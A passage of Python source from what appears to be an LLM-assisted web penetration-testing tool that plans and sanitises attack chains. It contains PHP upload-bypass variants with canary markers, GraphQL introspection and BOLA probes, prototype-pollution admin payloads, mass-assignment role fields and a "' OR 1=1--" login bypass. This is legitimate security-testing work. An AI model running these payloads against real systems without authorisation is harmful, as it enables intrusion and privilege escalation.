            source="fallback",
            steps=[{
                "action": "upload_variants",
                "path": upload_path or "/upload",
                "field": upload_field or "file",
                # Kept on the step for compatibility with existing report
                # readers. The action uses the bounded variants below.
                "files": {
                    upload_field or "file": {
                        "filename": "canary.jpg",
                        "content_base64": "/9j/4AAQSkZJRgABAQAAAQABAAD/",
                        "content_type": "image/jpeg",
                    },
                },
                "variants": [
                    {
                        "filename": "canary.jpg",
                        "content_base64": "/9j/4AAQSkZJRgABAQAAAQABAAD/",
                        "content_type": "image/jpeg",
                    },
                    {
                        "filename": "canary.php",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.php.jpg",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.jpg.php",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.phtml",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.php",
                        "content": "GIF89a<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.jpg",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.PHP",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.Php",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.pHp",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.php5",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.php7",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.pht",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.phar",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                    {
                        "filename": "canary.inc",
                        "content": "<?php echo 'WEB_CHAIN_PHP_CANARY'; ?>",
                        "content_type": "image/jpeg",
                        "marker": "WEB_CHAIN_PHP_CANARY",
                    },
                ],
                "note": "Try bounded upload variants and confirm only when the canary marker is returned.",
            }],
        ),
        "graphql_introspection_to_bola": Hypothesis(
            chain_type="graphql_introspection_to_bola",
            findings_used=findings,
            reasoning=(
                f"Fallback: query the GraphQL introspection schema at {graphql_path} to enumerate "
                f"all types and fields, then probe user/object queries with arbitrary IDs to test "
                f"for broken object-level authorization."
            ),
            confidence=0.5,
            source="fallback",
            steps=[
                {
                    "method": "POST",
                    "path": graphql_path,
                    "headers": {"Content-Type": "application/json"},
                    "body": {"query": "{__schema{types{name fields{name}}}}"},
                    "expect": {
                        "status_in": [200],
                        "body_contains": "__schema",
                    },
                    "note": "GraphQL introspection: confirm schema is exposed (not disabled)",
                },
                {
                    "method": "POST",
                    "path": graphql_path,
                    "headers": {"Content-Type": "application/json"},
                    "body": {"query": "{user(id: 1){id email role}}"},
                    "expect": {
                        "status_in": [200],
                        "body_does_not_contain": ["Unauthorized", "Forbidden", "not allowed"],
                    },
                    "note": "GraphQL BOLA: access user(id:1) object without ownership — missing authz = confirmed",
                },
            ],
        ),
        "prototype_pollution_to_privilege": Hypothesis(
            chain_type="prototype_pollution_to_privilege",
            findings_used=findings,
            reasoning=(
                f"Fallback: inject __proto__ or constructor.prototype into {json_merge_path} "
                f"JSON body and {login_path} query parameters to test whether server-side "
                f"prototype pollution propagates to access control checks."
            ),
            confidence=0.4,
            source="fallback",
            steps=[
                {
                    "method": "POST",
                    "path": json_merge_path,
                    "headers": {"Content-Type": "application/json"},
                    "body": {"__proto__": {"admin": True, "role": "admin"}},
                    "expect": {"status_in": [200, 201, 204]},
                    "note": "Prototype pollution via JSON body: inject __proto__.admin=true",
                },
                {
                    "method": "POST",
                    "path": json_merge_path,
                    "headers": {"Content-Type": "application/json"},
                    "body": {"constructor": {"prototype": {"admin": True}}},
                    "expect": {"status_in": [200, 201, 204]},
                    "note": "Prototype pollution via constructor.prototype path",
                },
                {
                    "method": "GET",
                    "path": protected_path,
                    "headers": {},
                    "body": None,
                    "expect": {
                        "status_in": [200, 201],
                        "body_does_not_contain": ["Unauthorized", "Forbidden", "403"],
                    },
                    "note": "Verify privileged endpoint is now reachable after prototype pollution",
                },
            ],
        ),
    }

    template_probe = hypotheses["ssti_to_rce"]
    template_probe.steps = [{
        "action": "any_of",
        "alternatives": template_probe.steps,
        "note": "Try template syntaxes independently; a match is a template-evaluation observation",
    }]
    template_probe.reasoning = "Probe alternative template syntaxes. A match does not establish command execution."
    hypotheses["insecure_deserialization_to_rce"].reasoning = (
        "Collect deserialization probe responses. Parser errors do not establish command execution."
    )
    hypotheses["race_condition_to_privilege"].steps[0]["note"] = (
        "Collect a sequential baseline response. Concurrent execution and state-change verification are pending."
    )
    if repeat_field not in registration_fields:
        hypotheses["mass_assignment_to_admin"].steps[0]["body"].pop(
            profile_spec["registration_repeat_field"], None
        )
    return hypotheses


def _unique_email(domain: str = "example.com") -> str:
    """Generate a unique email per run so repeated tests avoid duplicate user conflicts."""
    return f"mass_admin_{_unique_id()}@{domain}"


def _bind_bounded_upload_payload(steps: list[dict], fallback_steps: list[dict]) -> list[dict]:
    """Keep upload-family payloads in the curated workflow.

    The model may identify the upload route and assertions, but a raw
    multipart body from the model cannot provide a reliable boundary or a
    bounded file payload. Reuse the family payload for upload POST steps.
    """
    payload_step = next(
        (step for step in fallback_steps if isinstance(step.get("files"), dict)),
        None,
    )
    if not payload_step:
        return steps

    payload = payload_step["files"]
    upload_path = str(payload_step.get("path", ""))
    bound = []
    seen_upload_steps = set()
    for step in steps:
        current = dict(step)
        method = str(current.get("method", "GET")).upper()
        headers = dict(current.get("headers") or {})
        content_type = next(
            (str(value).lower() for key, value in headers.items()
             if str(key).lower() == "content-type"),
            "",
        )
        is_upload = (
            method == "POST"
            and ("multipart/form-data" in content_type
                 or str(current.get("path", "")) == upload_path
                 or "upload" in str(current.get("path", "")).lower())
        )
        if is_upload:
            current.pop("body", None)
            current["files"] = payload
            current["headers"] = {
                key: value for key, value in headers.items()
                if str(key).lower() != "content-type"
            }
            signature = (
                method,
                str(current.get("path", "")),
                repr(current.get("files")),
            )
            if signature in seen_upload_steps:
                continue
            seen_upload_steps.add(signature)
        bound.append(current)
    return bound


def _sanitize_steps(steps: list[dict], findings: list[dict] | None = None,
                    profile: str = "generic") -> list[dict]:
    """Sanitizes LLM-generated steps: normalizes methods, fixes common endpoint aliases,
    ensures required registration fields, and links registered credentials to subsequent login steps."""
    sanitized = []
    registered_email = None
    registered_password = None

    discovered_paths = set()
    if findings:
        for f in findings:
            val = str(f.get("value") or "")
            cleaned = _clean_path(val)
            if cleaned:
                discovered_paths.add(cleaned)

    def placeholder_names(value) -> set[str]:
        if isinstance(value, str):
            return set(re.findall(r"\{\{([A-Za-z_][A-Za-z0-9_]*)\}\}", value))
        if isinstance(value, dict):
            return set().union(*(placeholder_names(item) for item in value.values())) if value else set()
        if isinstance(value, (list, tuple)):
            return set().union(*(placeholder_names(item) for item in value)) if value else set()
        return set()

    for step_index, step in enumerate(steps):
        s = dict(step)
        if "method" in s:
            s["method"] = s["method"].upper()
        if s.get("body") is None:
            s["body"] = None

        profile_spec = get_profile(profile)
        route_aliases = profile_spec.get("route_aliases", {})
        if route_aliases and "path" in s:
            raw_path = s["path"]
            if not discovered_paths:
                s["path"] = route_aliases.get(raw_path, raw_path)
            elif raw_path not in discovered_paths:
                candidate = route_aliases.get(raw_path)
                if candidate in discovered_paths:
                    s["path"] = candidate

        # Check for registration-like steps to ensure valid structure
        path_lower = s.get("path", "").lower()
        if any(reg in path_lower for reg in ("/register", "/users", "/signup")) and s.get("method") == "POST":
            body = s.get("body") or {}
            if isinstance(body, dict):
                if "email" not in body or not body.get("email"):
                    body["email"] = _unique_email(
                        get_profile(profile)["registration_domain"]
                    )
                elif isinstance(body["email"], str) and not body["email"].startswith("{{"):
                    if not body["email"]:
                        body["email"] = _unique_email(
                            get_profile(profile)["registration_domain"]
                        )

                if "password" not in body or not body.get("password"):
                    body["password"] = "Password123!"
                registration_fields = set(profile_spec.get("registration_fields", ()))
                repeat_field = profile_spec.get("registration_repeat_field")
                if repeat_field in registration_fields and repeat_field not in body:
                    body[repeat_field] = body["password"]
                privilege_fields = set(profile_spec.get("privilege_fields", ()))
                for field in {"role", "isAdmin", "admin"} - privilege_fields:
                    body.pop(field, None)
                for field in privilege_fields:
                    if field in registration_fields and field not in body:
                        body[field] = True if field == "isAdmin" else "admin"
                s["body"] = body

                registered_email = body["email"]
                registered_password = body["password"]

        # If a login step follows a registration step, synchronize credentials
        if any(auth in path_lower for auth in ("/login", "/auth", "/signin")) and s.get("method") == "POST":
            body = s.get("body") or {}
            if isinstance(body, dict) and registered_email and registered_password:
                body["email"] = registered_email
                body["password"] = registered_password
                s["body"] = body

            # Correct common token extraction paths and bind a token when a
            # downstream step references it. LLM plans often assert that a
            # login token exists but omit the extraction needed by a later
            # Authorization header; fail that gap here, before validation.
            token_paths = profile_spec.get("token_paths", ("token",))
            expect = s.get("expect") or {}
            if isinstance(expect, dict):
                jh = expect.get("json_has", "")
                if jh == "token" and token_paths and s.get("path") in profile_spec.get("route_aliases", {}).values():
                    expect["json_has"] = token_paths[0]
                s["expect"] = expect

            extract = s.get("extract") or {}
            if isinstance(extract, dict):
                for name, path in list(extract.items()):
                    if "token" in name.lower() and path == "token" and token_paths and s.get("path") in profile_spec.get("route_aliases", {}).values():
                        extract[name] = token_paths[0]
                downstream_names = set().union(*(
                    placeholder_names(candidate)
                    for candidate in steps[step_index + 1:]
                )) if step_index + 1 < len(steps) else set()
                asserted_token_path = (
                    expect.get("json_has")
                    if isinstance(expect, dict)
                    and isinstance(expect.get("json_has"), str)
                    and "token" in expect["json_has"].casefold()
                    else (token_paths[0] if token_paths else None)
                )
                if isinstance(asserted_token_path, str) and asserted_token_path:
                    for name in downstream_names:
                        if ("token" in name.casefold()
                                and not name.casefold().startswith("forged_")
                                and name not in extract):
                            extract[name] = asserted_token_path
                s["extract"] = extract

        sanitized.append(s)
    return sanitized


def _ensure_login_steps_have_email(steps: list[dict], profile: str = "generic") -> list[dict]:
    """If the LLM provided an empty body for a login step without prior registration,
    populate it with standard authentication-bypass payload so the request is testable."""
    out = []
    has_registration = any(
        any(reg in s.get("path", "").lower() for reg in ("/register", "/users", "/signup"))
        and s.get("method", "").upper() == "POST"
        for s in steps
    )
    for s in steps:
        step = dict(s)
        path_lower = step.get("path", "").lower()
        if any(auth in path_lower for auth in ("/login", "/auth", "/signin")) and step.get("method", "").upper() == "POST":
            body = step.get("body") or {}
            profile_spec = get_profile(profile)
            if isinstance(body, dict) and not has_registration and profile_spec.get("auth_bypass_payload"):
                payload = profile_spec["auth_bypass_payload"]
                body.update({key: value for key, value in payload.items() if key not in body or not body[key]})
                if "email" not in body or not body.get("email"):
                    body["email"] = "' OR 1=1--"
                if "password" not in body or not body.get("password"):
                    body["password"] = "x"
                step["body"] = body
        out.append(step)
    return out

def _parse_confidence(parsed: dict) -> float:
    """Extract a confidence score from the LLM's JSON response.
    Accepts 'confidence' as a float 0.0–1.0 or as a percentage 0–100.
    Falls back to a heuristic based on the 'plausible' boolean.

    Malformed values such as NaN, inf, or non-finite numbers must be rejected so
    they do not poison the chain-selection threshold logic.
    """
    raw = parsed.get("confidence")
    if raw is not None:
        try:
            val = float(raw)
            if not math.isfinite(val):
                raise ValueError("non-finite confidence score")
            # If formatted as a percentage (e.g. 20..100)
            if 2.0 <= val <= 100.0:
                val = val / 100.0
            return max(0.0, min(1.0, val))
        except (TypeError, ValueError):
            pass
    # Heuristic fallback: plausible=true -> 0.7, false -> 0.2
    if parsed.get("plausible"):
        return 0.7
    return 0.2


def generate_hypotheses(findings: list[dict], threshold: float | None = None,
                        target_chains: list[str] | None = None,
                        profile: str = "generic",
                        use_llm: bool = True,
                        principal_context: dict | None = None) -> list[Hypothesis]:
    """Takes normalized findings, returns candidate (unvalidated) Hypotheses.

    All findings are offered to every chain pattern, because a real chain spans
    multiple finding categories (an injectable endpoint + an object endpoint,
    a key exposure + an admin endpoint, etc.).

    Args:
        findings:      Normalised finding dicts from normalizer.normalize().
        threshold:     LLM confidence threshold override (0.0–1.0).
        target_chains: If provided, only generate hypotheses for these chain types.
                       Used by action masking to skip post-auth chains in Pass 1
                       and target only post-auth chains in Pass 2.

    Strategy (v2 — confidence-based):
    - The LLM is queried for a confidence score (0.0–1.0) and concrete steps.
    - If confidence ≥ threshold: LLM steps are the *primary* attempt; curated
      fallback steps are kept as a safety net in case LLM steps fail validation.
    - If confidence < threshold: curated fallback steps are primary; LLM steps
      are kept as an alternative in case fallback steps fail.
    - The validator (validate_all) tries both, preferring the primary, and
      promotes whichever set succeeds.
    """
    import time

    findings = [finding for finding in (findings or [])
                if isinstance(finding, dict)
                and not finding.get("spa_fallback")
                and finding.get("type") != "spa_fallback_group"]

    hypotheses: list[Hypothesis] = []
    if not findings:
        return hypotheses

    active_threshold = threshold if threshold is not None else LLM_CONFIDENCE_THRESHOLD
    active_chains = target_chains if target_chains is not None else CHAIN_TYPES
    active_chains, excluded = filter_stack_incompatible_chains(findings, active_chains)
    known_principal = principal_summary(principal_context)
    known_rank = privilege_rank(known_principal.get("principal_role"))
    if known_rank is not None:
        blocked = [chain for chain in active_chains
                   if (chain == "jwt_forgery_to_admin"
                       and known_rank >= privilege_rank("admin"))
                   or (chain in IDOR_FAMILIES - {"multi_session_idor_read"}
                       and known_rank != privilege_rank("regular"))]
        active_chains = [chain for chain in active_chains if chain not in blocked]
        for chain in blocked:
            reason = ("current principal is not a regular-user baseline"
                      if chain in IDOR_FAMILIES
                      else "current principal already has admin-level role")
            print(f"[react_loop] skipping {chain}: {reason}")
    for chain in excluded:
        print(f"[react_loop] skipping {chain}: incompatible with observed stack metadata")

    # The two production families use the same deterministic contract path
    # whether callers request the legacy react loop or the RAG wrapper. This
    # prevents a separate public API path from reintroducing model-authored
    # executable plans.
    from config.settings import LIMITED_AUTOMATED_CHAIN_TYPES
    deterministic_chains = [chain for chain in active_chains
                            if chain in LIMITED_AUTOMATED_CHAIN_TYPES]
    deterministic = []
    if deterministic_chains:
        from reasoning.chain_contracts import generate_deterministic_hypotheses
        deterministic = generate_deterministic_hypotheses(
            findings, profile=profile, target_chains=deterministic_chains,
        )
        for hypothesis in deterministic:
            hypothesis.principal_context = dict(known_principal)
        active_chains = [chain for chain in active_chains
                         if chain not in LIMITED_AUTOMATED_CHAIN_TYPES]
    if not active_chains:
        return deterministic

    fallback_by_type = _get_fallback_hypotheses(findings, profile=profile)

    if not use_llm:
        bounded_hypotheses = [fallback_by_type[chain] for chain in active_chains
                              if chain in fallback_by_type
                              and _fallback_is_route_bound(fallback_by_type[chain], findings)
                              and _chain_is_supported(chain, findings, profile)]
        for hypothesis in bounded_hypotheses:
            hypothesis.principal_context = dict(known_principal)
            hypothesis.steps = ensure_chain_controls(hypothesis.chain_type, hypothesis.steps)
            hypothesis.fallback_steps = ensure_chain_controls(
                hypothesis.chain_type, hypothesis.fallback_steps,
            )
        return deterministic + bounded_hypotheses

    for chain_type in active_chains:
        if not _chain_is_supported(chain_type, findings, profile):
            print(f"[react_loop] skipping {chain_type}: no supporting recon signal")
            continue
        if chain_type in {"nosql_injection_login", "credential_login", "python_eval_to_rce"}:
            bounded = fallback_by_type.get(chain_type)
            if bounded and _fallback_is_route_bound(bounded, findings):
                hypotheses.append(bounded)
                print(f"[react_loop] {chain_type}: using bounded evidence-bound template")
            else:
                print(f"[react_loop] {chain_type}: no observed route binds the bounded template")
            continue
        if not _family_has_llm_signal(chain_type, findings):
            print(f"[react_loop] skipping {chain_type}: no supporting finding class or marker")
            continue
        prompt = _build_prompt(chain_type, findings, profile=profile,
                               principal_context=known_principal)
        llm_steps = None
        llm_reasoning = None
        llm_confidence = 0.0

        try:
            raw_response = ask_llm(prompt, max_tokens=LLM_MAX_TOKENS)
            parsed = _extract_json(raw_response)
            if parsed:
                llm_confidence = _parse_confidence(parsed)
                llm_reasoning = parsed.get("reasoning", "")
                raw_steps = parsed.get("steps")
                if isinstance(raw_steps, list) and raw_steps:
                    llm_steps = _sanitize_steps(raw_steps, findings=findings, profile=profile)
                    llm_steps = _ensure_login_steps_have_email(llm_steps, profile=profile)
                    unobserved = unobserved_step_paths(llm_steps, findings)
                    if unobserved:
                        print(f"[react_loop] {chain_type}: rejected LLM plan; path not in observed or profile-declared routes: {unobserved[0]}")
                        llm_steps = None
                if isinstance(raw_steps, list) and raw_steps and llm_steps:
                    print(f"[react_loop] LLM assessed {chain_type}: "
                          f"confidence={llm_confidence:.2f}, "
                          f"{len(llm_steps)} steps proposed.")
                else:
                    print(f"[react_loop] LLM assessed {chain_type}: "
                          f"confidence={llm_confidence:.2f}, no steps.")
                    if llm_reasoning:
                        print(f"[react_loop] reasoning: {llm_reasoning[:120]}…")
            else:
                print(f"[react_loop] could not parse LLM response for "
                      f"{chain_type} — will use curated fallback.")
                if raw_response:
                    preview = raw_response.strip().replace("\n", " ")[:120]
                    print(f"[react_loop] raw response preview: {preview}…")
        except RuntimeError as e:
            print(f"[react_loop] LLM call failed for {chain_type}: {e} — "
                  f"will use curated fallback.")

        fallback = fallback_by_type.get(chain_type)
        if fallback and not _fallback_is_route_bound(fallback, findings):
            print(f"[react_loop] {chain_type}: deterministic fallback skipped; no observed route binds every step")
            fallback = None

        if chain_type == "file_upload_to_rce" and fallback and llm_steps:
            if fallback.steps and fallback.steps[0].get("action") == "upload_variants":
                llm_steps = [dict(fallback.steps[0])]
            else:
                llm_steps = _bind_bounded_upload_payload(llm_steps, fallback.steps)

        # Decision: which steps go primary, which go as backup?
        if llm_steps and llm_confidence >= active_threshold:
            # HIGH confidence: LLM steps are primary
            primary_steps = llm_steps
            primary_source = "llm"
            backup_steps = fallback.steps if fallback else []
            reasoning = llm_reasoning or (fallback.reasoning if fallback else "")
            print(f"[react_loop] → {chain_type}: LLM steps PRIMARY "
                  f"(confidence {llm_confidence:.2f} ≥ {active_threshold})")
        elif llm_steps and llm_confidence < active_threshold:
            # LOW confidence: fallback steps are primary, LLM steps are backup
            primary_steps = fallback.steps if fallback else llm_steps
            primary_source = "fallback" if fallback else "llm"
            backup_steps = llm_steps if fallback else []
            reasoning = llm_reasoning or (fallback.reasoning if fallback else "")
            print(f"[react_loop] → {chain_type}: fallback steps PRIMARY "
                  f"(confidence {llm_confidence:.2f} < {active_threshold}), "
                  f"LLM steps kept as backup")
        else:
            # No LLM steps: use a fallback only when it is route-bound.
            primary_steps = fallback.steps if fallback else []
            primary_source = "fallback"
            backup_steps = []
            reasoning = fallback.reasoning if fallback else "No steps available."
            if fallback:
                print(f"[react_loop] → {chain_type}: fallback steps only (no LLM steps available)")
            else:
                print(f"[react_loop] → {chain_type}: no executable plan (no observed route binds the fallback)")

        if primary_steps or backup_steps:
            primary_steps = ensure_chain_controls(chain_type, primary_steps)
            backup_steps = ensure_chain_controls(chain_type, backup_steps)
            h = Hypothesis(
                chain_type=chain_type,
                findings_used=findings,
                reasoning=reasoning,
                steps=primary_steps,
                confidence=llm_confidence,
                source=primary_source,
                fallback_steps=backup_steps,
                principal_context=dict(known_principal),
            )
            hypotheses.append(h)

        if LLM_RATE_LIMIT_DELAY > 0:
            time.sleep(LLM_RATE_LIMIT_DELAY)

    # Final safety net (should never be needed given the above logic)
    if not hypotheses:
        print("[react_loop] No executable hypotheses generated — all fallback routes were unbound.")
        hypotheses = [fallback_by_type[c] for c in active_chains
                      if c in fallback_by_type and
                      _fallback_is_route_bound(fallback_by_type[c], findings) and
                      _chain_is_supported(c, findings, profile) and
                      (get_profile(profile).get("allow_unsignaled_chains") or _chain_has_signal(c, findings))]
        for hypothesis in hypotheses:
            hypothesis.principal_context = dict(known_principal)
            hypothesis.steps = ensure_chain_controls(hypothesis.chain_type, hypothesis.steps)
            hypothesis.fallback_steps = ensure_chain_controls(
                hypothesis.chain_type, hypothesis.fallback_steps,
            )

    return deterministic + hypotheses
